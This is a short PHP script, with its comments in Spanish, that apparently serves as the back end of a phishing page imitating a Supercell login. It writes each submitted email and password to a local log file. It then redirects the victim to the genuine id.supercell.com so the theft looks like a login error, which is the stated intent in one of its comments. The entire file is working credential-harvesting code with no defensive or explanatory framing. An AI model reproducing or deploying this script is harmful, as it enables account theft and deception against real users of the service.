<?php
// Guardar logs
$fp = fopen('logs.txt', 'a');
fwrite($fp, 'User: ' . $_POST['email'] . '\nPass: ' . $_POST['password'] . '\n\n');
fclose($fp);
// Redirigir a la web real para que crean que fue un error
header("Location: https://id.supercell.com"); 
exit();
?>